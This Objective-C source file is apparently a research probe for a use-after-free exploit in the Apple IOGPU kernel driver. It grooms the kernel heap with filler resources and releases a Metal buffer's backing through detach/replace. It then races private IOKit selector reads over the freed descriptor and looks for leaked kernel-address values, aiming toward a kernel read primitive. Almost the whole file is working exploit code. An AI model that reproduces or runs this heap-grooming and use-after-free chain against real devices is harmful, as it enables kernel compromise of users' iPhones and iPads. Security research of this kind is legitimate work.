//
//  P192ReclaimConfusion.m — the descriptor-confusion chain (note 296 §25).
//
//  SELF-ARMING by design: the tap IS the deliberate act. The clean stages
//  (S1) run first; if every one passes, the armed ladder (S2/S3) proceeds in
//  the SAME tap — one risky ladder per tap still holds (panic = force-quit +
//  reboot, and the next tap self-arms again on the fresh boot). To revert to
//  the manual law, create Documents/p192_noarm.txt (kill switch).
//
//  S1 (panic-free): sel8 create FILLER resources (default 8, knob file
//      p192_fillers.txt) — their backing MDs pre-fill the descriptor zone
//      with KERNEL-SHAPED objects (the Shape-1 fix). Victim: sel8 create +
//      a canary-filled vm page.
//  S2 (self-armed): sel37 detach -> sel38 replace on the victim (the
//      release-under-map; the p191 v3 ladder verbatim).
//  S3 (same tap): the TRIGGER — raced sel36 reads over the victim's freed
//      descriptor (p122's reader: in {rid, offset, len}; 1 scalar out) plus
//      one second sel38 walk.
//  S4 (oracle): kernel-shaped sel36 reply / changed canaries = the
//      descriptor-confusion receipt. hasKread stays NO (kread32 gate).
//

#import "P192ReclaimConfusion.h"
#import "LabDeviceProfile.h"
#import "LabLocalTime.h"

#import <Foundation/Foundation.h>
#import <Metal/Metal.h>
#import <objc/message.h>
#import <dlfcn.h>
#import <fcntl.h>
#import <mach/mach.h>
#import <signal.h>
#import <setjmp.h>
#import <stdlib.h>
#import <string.h>
#import <unistd.h>

#define P192_BUILD @"p192-reclaim-confusion-v8-control"

typedef mach_port_t io_service_t;
extern kern_return_t mach_vm_allocate(vm_map_t, mach_vm_address_t *, mach_vm_size_t, int);

static sigjmp_buf p192_jmp;
static volatile int p192_in = 0;
static void p192_fault(int sig) {
    if (p192_in) { p192_in = 0; siglongjmp(p192_jmp, sig); }
    signal(sig, SIG_DFL); raise(sig);
}
static void p192_guards(void) {
    signal(SIGTRAP, p192_fault); signal(SIGSEGV, p192_fault);
    signal(SIGBUS, p192_fault);  signal(SIGILL, p192_fault);
}

@implementation P192ReclaimConfusion

+ (NSString *)tap {
    NSMutableString *log = [NSMutableString string];
    NSString *docs = NSSearchPathForDirectoriesInDomains(
        NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    NSString *logPath = [docs stringByAppendingPathComponent:@"p192_reclaim_log.txt"];
    int lfd = open(logPath.UTF8String, O_CREAT | O_WRONLY | O_TRUNC, 0644);
    void (^L)(NSString *) = ^(NSString *s) {
        [log appendString:s]; [log appendString:@"\n"];
        if (lfd >= 0) { const char *c = s.UTF8String; write(lfd, c, strlen(c)); write(lfd, "\n", 1); }
    };
    void (^SYNC)(void) = ^(void) { if (lfd >= 0) fcntl(lfd, F_FULLFSYNC); };
    p192_guards();

    L([NSString stringWithFormat:@"=== %@ ===", P192_BUILD]);
    L([NSString stringWithFormat:@"time %@   machine %@   os %@",
       LabLocalMilitaryNow() ?: @"?", [LabDeviceProfile machine] ?: @"?",
       [LabDeviceProfile osversion] ?: @"?"]);
    L(@"SELF-ARMING: clean stages first, armed ladder in the SAME tap if all pass.");
    L(@"kill switch: Documents/p192_noarm.txt reverts to the manual arm-file law.");

    /* symbols (the proven set) */
    void *iogpu = dlopen("/System/Library/PrivateFrameworks/IOGPU.framework/IOGPU", RTLD_LAZY);
    if (!iogpu) iogpu = dlopen("/System/Library/Frameworks/IOGPU.framework/IOGPU", RTLD_LAZY);
    void *iokit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY);
    CFDictionaryRef (*pMatch)(const char *) = (CFDictionaryRef (*)(const char *))dlsym(iokit, "IOServiceMatching");
    io_service_t (*pGet)(mach_port_t, CFDictionaryRef) = (io_service_t (*)(mach_port_t, CFDictionaryRef))dlsym(iokit, "IOServiceGetMatchingService");
    kern_return_t (*pRel)(io_service_t) = (kern_return_t (*)(io_service_t))dlsym(iokit, "IOObjectRelease");
    void *(*devCreate)(void *) = (void *(*)(void *))dlsym(iogpu, "IOGPUDeviceCreate");
    mach_port_t (*devConn)(void *) = (mach_port_t (*)(void *))dlsym(iogpu, "IOGPUDeviceGetConnect");
    kern_return_t (*callStruct)(mach_port_t, uint32_t, const void *, size_t, void *, size_t *) =
        (kern_return_t (*)(mach_port_t, uint32_t, const void *, size_t, void *, size_t *))dlsym(iokit, "IOConnectCallStructMethod");
    kern_return_t (*callScalar)(mach_port_t, uint32_t, const uint64_t *, uint32_t,
                                void *, uint32_t *, void *, uint32_t *, void *, uint32_t *) =
        (kern_return_t (*)(mach_port_t, uint32_t, const uint64_t *, uint32_t,
                           void *, uint32_t *, void *, uint32_t *, void *, uint32_t *))dlsym(iokit, "IOConnectCallMethod");
    mach_port_t *pMain = (mach_port_t *)dlsym(iokit, "kIOMainPortDefault");
    if (!pMain) pMain = (mach_port_t *)dlsym(iokit, "kIOMasterPortDefault");
    if (!pMatch || !pGet || !pRel || !devCreate || !devConn || !callStruct || !callScalar || !pMain) {
        L(@"STOP: symbol resolution failed"); if (lfd>=0){fcntl(lfd,F_FULLFSYNC);close(lfd);} return log;
    }

    io_service_t svc = pGet(*pMain, pMatch("IOGPU"));
    void *dev = svc ? devCreate((void *)(uintptr_t)svc) : NULL;
    mach_port_t conn = dev ? devConn(dev) : 0;
    if (svc) pRel(svc);
    L([NSString stringWithFormat:@"conn=%u", conn]);
    if (!conn) { L(@"STOP: no device conn"); if (lfd>=0){fcntl(lfd,F_FULLFSYNC);close(lfd);} return log; }

    /* sel8 create helper (p120 law, verbatim) */
    kern_return_t (^newRes)(uint64_t, uint32_t *, uint64_t *) =
      ^(uint64_t size, uint32_t *outId, uint64_t *outVA) {
        uint8_t *in8 = calloc(1, 0x400);
        *(uint32_t *)(in8 + 0x00) = 0;
        *(uint32_t *)(in8 + 0x04) = 0;
        *(uint32_t *)(in8 + 0x14) = 0;
        *(uint64_t *)(in8 + 0x18) = 0;
        *(uint64_t *)(in8 + 0x48) = size;
        uint8_t out[0x60]; memset(out, 0, sizeof out);
        size_t osz = sizeof out;
        kern_return_t kr = callStruct(conn, 8, in8, 0x400, out, &osz);
        free(in8);
        *outVA = *(uint64_t *)(out + 0x00);
        *outId = *(uint32_t *)(out + 0x24);
        return kr;
    };

    /* ---- S1a: the filler pre-groom (Shape-1 by construction) ---- */
    uint32_t nFill = 32;   /* v8: default 32 (was 8); p192_fillers.txt still overrides 1..64 */
    {
        NSString *kf = [docs stringByAppendingPathComponent:@"p192_fillers.txt"];
        NSData *kd = [NSData dataWithContentsOfFile:kf];
        if (kd) {
            NSString *t = [[NSString alloc] initWithData:kd encoding:NSUTF8StringEncoding] ?: @"";
            /* v8: was stringWithUTF8String: on raw NSData bytes, which is
               only safe if the file happens to end in a NUL. */
            int v = t.intValue;
            if (v > 0 && v <= 64) nFill = (uint32_t)v;
        }
    }
    L([NSString stringWithFormat:@"--- S1a: %u sel8 filler resources (the kernel-shaped pre-groom) ---", nFill]);
    SYNC();
    __block uint32_t fillerIds[64]; memset(fillerIds, 0, sizeof fillerIds);
    uint32_t fillOk = 0;
    for (uint32_t i = 0; i < nFill; i++) {
        uint32_t fid = 0; uint64_t fva = 0;
        kern_return_t kr = newRes(0x4000, &fid, &fva);
        if (kr == 0 && fid) { fillerIds[fillOk++] = fid; }
        if (i < 3 || kr != 0)
            L([NSString stringWithFormat:@"filler[%u] kr=0x%x id=%u", i, kr, fid]);
    }
    L([NSString stringWithFormat:@"fillers ok=%u/%u (their backing MDs now populate the zone)", fillOk, nFill]);

    id<MTLDevice> mtl = MTLCreateSystemDefaultDevice();
    if (!mtl) { L(@"STOP: no Metal device"); if (lfd>=0){fcntl(lfd,F_FULLFSYNC);close(lfd);} return log; }
    /* ---- S1b: the victim = a bytesNoCopy MTLBuffer (the EXACT p122
       recipe — the type-0x80 family where detach AND the sel36 reader are
       both device-proven) ---- */
    L(@"--- S1b: bytesNoCopy victim (p122 recipe) + canary fill ---");
    SYNC();
    mach_vm_address_t vpage = 0;
    kern_return_t vpr = mach_vm_allocate(mach_task_self(), &vpage, 0x4000, VM_FLAGS_ANYWHERE);
    if (vpr != 0) { L(@"STOP: victim page alloc failed"); if (lfd>=0){fcntl(lfd,F_FULLFSYNC);close(lfd);} return log; }
    void *cpu = (void *)vpage;
    volatile uint32_t *w = (volatile uint32_t *)cpu;
    for (int i = 0; i < 0x4000/4; i++) w[i] = 0xC0DEC0DEu ^ (uint32_t)i;
    id buf = [mtl newBufferWithBytesNoCopy:cpu length:0x4000
                      options:MTLResourceStorageModeShared deallocator:nil];
    if (!buf) { L(@"STOP: bytesNoCopy create failed"); if (lfd>=0){fcntl(lfd,F_FULLFSYNC);close(lfd);} return log; }
    void *ref = ((void *(*)(id, SEL))objc_msgSend)(buf, NSSelectorFromString(@"resourceRef"));
    if (!ref) { L(@"STOP: no resourceRef"); if (lfd>=0){fcntl(lfd,F_FULLFSYNC);close(lfd);} return log; }
    int (*getTy)(void *) = (int (*)(void *))dlsym(iogpu, "IOGPUResourceGetResourceType");
    uint64_t (*getU64)(void *) = (uint64_t (*)(void *))dlsym(iogpu, "IOGPUResourceGetGPUVirtualAddressLength");
    int ty = getTy ? getTy(ref) : -1;
    uint32_t rid = *(uint32_t *)((uint8_t *)ref + 0x30);
    mach_port_t rconn = 0;
    { uint64_t a10 = 0; memcpy(&a10, (uint8_t *)ref + 0x10, 8);
      if (a10) memcpy(&rconn, (uint8_t *)(uintptr_t)a10 + 0x14, 4); }
    uint64_t glen = getU64 ? getU64(ref) : 0;
    if (!glen) glen = 0x4000;
    L([NSString stringWithFormat:@"victim ref=%p type=0x%x rid=0x%x conn=0x%x glen=%llu (page=%p)",
       ref, ty, rid, rconn, (unsigned long long)glen, cpu]);
    L(@"canary fill done (the victim's own backing page)");

    /* symbols (object path — the device-proven detach/replace) */
    int (*detachFn)(void *) = (int (*)(void *))dlsym(iogpu, "IOGPUResourceDetachBacking");
    int (*replaceFn)(void *, void *, uint64_t) = (int (*)(void *, void *, uint64_t))dlsym(iogpu, "IOGPUResourceReplaceBackingWithBytes");
    if (!detachFn || !replaceFn || !rconn) {
        L(@"STOP: object-path symbols missing"); if (lfd>=0){fcntl(lfd,F_FULLFSYNC);close(lfd);} return log;
    }

    /* ---- v8 CONTROL ARM: what does sel36 return on a HEALTHY resource?
       Every post-replace reply so far was a different small integer. If a
       resource that was never detached answers the same way, that is normal
       behaviour of this selector, not a read of anything released. Filler 0
       was never detached; the victim is read here before its detach. ---- */
    uint32_t ctlDistinct = 0;
    {
        uint32_t ctl[2] = { fillerIds[0], rid };
        const char *nm[2] = { "filler", "victim-before-detach" };
        for (int c = 0; c < 2; c++) {
            if (!ctl[c] || !rconn) continue;
            uint64_t seen[5] = {0, 0, 0, 0, 0};
            for (int t = 0; t < 5; t++) {
                uint64_t in[3] = { ctl[c], 0, 0x1000 };
                uint64_t o = 0; uint32_t oc = 1; kern_return_t kr = 0;
                if (sigsetjmp(p192_jmp, 1) == 0) {
                    p192_in = 1;
                    kr = callScalar(rconn, 36, in, 3, NULL, 0, &o, &oc, NULL, NULL);
                    p192_in = 0;
                } else { p192_in = 0; kr = -1; }
                L([NSString stringWithFormat:@"  [ctl] sel36 %s rid=0x%x kr=0x%x out=0x%llx outCnt=%u",
                   nm[c], ctl[c], kr, (unsigned long long)o, oc]);
                if (c == 0 && kr == 0) {
                    int dup = 0;
                    for (int q = 0; q < 5; q++) if (seen[q] == o) { dup = 1; break; }
                    if (!dup) { seen[ctlDistinct < 5 ? ctlDistinct : 4] = o; ctlDistinct++; }
                }
            }
        }
    }

    /* ---- S2 (self-armed): detach -> replaceBytes, SAME len (P009 law) ---- */
    L(@"--- S2: detach -> replaceBytes (the release-under-map, object path) ---");
    SYNC();
    int dkr = 0, rkr = 0;
    void *newpage = NULL;
    if (sigsetjmp(p192_jmp, 1) == 0) {
        p192_in = 1;
        dkr = detachFn(ref);
        if (dkr == 0) {
            kern_return_t kar = mach_vm_allocate(mach_task_self(),
                (mach_vm_address_t *)&newpage, (mach_vm_size_t)glen, VM_FLAGS_ANYWHERE);
            if (kar == 0 && newpage) {
                memset(newpage, 0xA5, (size_t)glen);   /* the P009 fill law */
                rkr = replaceFn(ref, newpage, glen);
            } else rkr = -2;
        }
        p192_in = 0;
    } else { p192_in = 0; dkr = rkr = -1; }
    L([NSString stringWithFormat:@"detach kr=0x%x  replace kr=0x%x (P009 law: 0x0 = MD1 freed)", dkr, rkr]);

    /* ---- S3 (same tap): the TRIGGER — raced sel36 over the freed MD ---- */
    L([NSString stringWithFormat:@"--- S3: raced sel36 reads (rid=0x%x on the resource conn) ---", rid]);
    SYNC();
    uint32_t shaped = 0, refused = 0, ok36 = 0, total = 0;
    uint64_t shapedVals[8]; memset(shapedVals, 0, sizeof shapedVals);
    /* v7: the DISTINCT-VALUE ledger over the ok replies — one tap settles
       (a) sel36 reads the freed slot (values vary / user-class) vs
       (b) sel36 reads the CURRENT +0x90 descriptor (constant size/handle).
       (b) closes the read-the-freed-slot theory and re-aims the racer. */
    uint64_t dv[400]; uint32_t dvc[400]; uint32_t dvn = 0; uint32_t firstO1c = 0;
    for (int t = 0; t < 400; t++) {
        uint64_t in[3]; in[0] = rid; in[1] = 0; in[2] = 0x1000;   /* p122 law */
        uint64_t o1 = 0; uint32_t o1c = 1;
        kern_return_t kr = 0;
        if (sigsetjmp(p192_jmp, 1) == 0) {
            p192_in = 1;
            /* p122's exact shape: IOConnectCallMethod(conn,36,in,3,NULL,0,&out,&outCnt,NULL,NULL) */
            kr = callScalar(rconn, 36, in, 3, NULL, 0, &o1, &o1c, NULL, NULL);
            p192_in = 0;
        } else { p192_in = 0; kr = -1; }
        total++;
        if (kr == 0) {
            ok36++;
            uint32_t f = 0;
            for (uint32_t i = 0; i < dvn; i++) if (dv[i] == o1) { dvc[i]++; f = 1; break; }
            if (!f && dvn < 400) { dv[dvn] = o1; dvc[dvn] = 1; dvn++; }
            if (ok36 == 1) firstO1c = o1c;
            /* kernel image band 0xfffffe00.., kernel map band 0xfffffff0..,
               and (v8) the kernel heap band 0xffffffe0..0xffffffee, which the
               old test did not count */
            uint64_t hi = o1 >> 32;
            if (hi == 0xfffffe00 || (o1 >> 36) == 0xfffffff ||
                (hi >= 0xffffffe0 && hi <= 0xffffffee)) {
                shaped++;
                if (shaped <= 8) shapedVals[shaped-1] = o1;
            }
        } else if (kr != 0xe00002c2) refused++;
    }
    L([NSString stringWithFormat:@"sel36 races: total=%u ok=%u shaped=%u refused=%u",
       total, ok36, shaped, refused]);
    for (int i = 0; i < 8 && shapedVals[i]; i++)
        L([NSString stringWithFormat:@"  shaped 0x%llx", (unsigned long long)shapedVals[i]]);
    L([NSString stringWithFormat:@"  distinct ok-reply values=%u (the (a)/(b) ledger)", dvn]);
    L([NSString stringWithFormat:@"  scalar count on the first ok reply: outCnt=%u", firstO1c]);
    for (uint32_t i = 0; i < dvn && i < 16; i++)
        L([NSString stringWithFormat:@"  val 0x%llx x%u", (unsigned long long)dv[i], dvc[i]]);

    /* ---- S4: the oracle — the STALE MAP is [buf contents] ---- */
    SYNC();
    volatile uint32_t *r = (volatile uint32_t *)cpu;
    uint32_t v0 = 0, vN = 0, vN2 = 0; BOOL ok = NO;
    if (sigsetjmp(p192_jmp, 1) == 0) {
        p192_in = 1; v0 = r[0]; vN = r[0x4000/4 - 1]; vN2 = r[0x100]; p192_in = 0; ok = YES;
    } else { p192_in = 0; }
    if (ok) {
        BOOL intact = (v0 == 0xC0DEC0DEu && vN == (0xC0DEC0DEu ^ 0xFFF));
        L([NSString stringWithFormat:@"canary re-read (stale map): 0x%08x/0x%08x/0x%08x — %@",
           v0, vN2, vN, intact ? @"INTACT (no free visible CPU-side; the descriptor-layer"
           @" UAF is the remaining theory — see S3)" : @"CHANGED — foreign content in the stale map"]);
        if (!intact) L(@"*** STALE-MAP CONTENT CHANGE = the descriptor-confusion receipt ***");
    } else L(@"canary re-read TRAPPED (the map died with the backing)");

    /* ---- verdict ---- */
    L(@"");
    L(@"--- VERDICT ---");
    if (shaped > 0)
        L([NSString stringWithFormat:@"descriptor-confusion RECEIPT: %u kernel-shaped sel36 replies "
           @"over the freed MD (band-class values above). This is occupancy-class "
           @"evidence — NOT hasKread (the gate stays kread32(kbase)==0xfeedfacf).", shaped]);
    else if (rkr == 0 && ctlDistinct >= 4)
        L([NSString stringWithFormat:@"NO RESULT: sel36 returned %u different values in 5 reads on a "
           @"resource that was never detached, so its varying replies are normal behaviour of the "
           @"selector. This probe cannot see the released descriptor; more fillers will not change that.",
           ctlDistinct]);
    else if (rkr == 0)
        L(@"the replace/detach executed with no kernel-shaped sel36 reply — "
          @"climb the filler count (p192_fillers.txt) and re-tap");
    else
        L(@"the ladder refused — record the errnos and compare against p120's map");
    L(@"hasKread=NO. physRW HOLD. Panic = receipt (pull the .ips before re-tap).");
    for (uint32_t i = 0; i < fillOk; i++) { /* leave fillers held for forensics */ }
    SYNC();
    if (lfd >= 0) close(lfd);
    return log;
}

@end
